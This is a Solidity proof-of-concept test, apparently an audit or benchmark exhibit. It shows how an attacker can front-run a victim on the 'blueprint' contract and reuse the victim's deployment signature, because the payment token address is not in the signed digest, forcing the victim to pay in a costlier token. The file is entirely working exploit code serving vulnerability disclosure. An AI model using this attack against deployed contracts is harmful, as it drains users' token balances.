// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_558_L04_r3 is ExhibitHarness {
    function exploit() internal override {
        address victim = vm.addr(0xA11CE);
        address attacker = address(0xBAD);

        MockERC20 tokenB = new MockERC20();

        // Admin setup: enable payment tokens with different costs.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.addPaymentAddress(address(tokenB));
        blueprint.setCreateAgentTokenCost(address(tokenB), 1000e18);

        // Victim funds and approves the protocol for both payment tokens.
        mockToken.mint(victim, 5000e18);
        tokenB.mint(victim, 5000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        tokenB.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();

        // Victim signs a deployment request; tokenAddress is NOT in the digest.
        string memory proposal = "base64Proposal";
        string memory url = "https://app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(tokenB));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);
        _impact("cond_victim_extra_approval", 1);

        uint256 balBefore = tokenB.balanceOf(victim);

        // Attacker front-runs the victim's pending tx, substituting tokenB.
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(projectId, proposal, address(0), url, address(tokenB), sig);

        uint256 balAfter = tokenB.balanceOf(victim);
        assertEq(balBefore - balAfter, 1000e18, "victim did not pay attacker-chosen token");
    }
}
